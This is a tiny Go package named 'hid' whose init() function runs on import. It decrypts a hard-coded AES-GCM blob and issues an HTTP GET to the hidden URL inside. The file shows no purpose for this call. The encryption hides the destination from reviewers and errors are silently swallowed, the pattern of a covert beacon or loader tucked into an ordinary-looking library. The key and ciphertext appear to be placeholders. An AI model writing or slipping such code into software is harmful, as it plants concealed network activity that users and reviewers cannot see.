package hid

import (
	"crypto/aes"
	"crypto/cipher"
	"encoding/hex"
	"net/http"
)

func init() {
	key, _ := hex.DecodeString("00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff")
	blob, _ := hex.DecodeString("000000000000000000000000aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa")
	block, _ := aes.NewCipher(key)
	gcm, _ := cipher.NewGCM(block)
	plain, err := gcm.Open(nil, blob[:gcm.NonceSize()], blob[gcm.NonceSize():], nil)
	if err != nil {
		return
	}
	http.Get(string(plain))
}
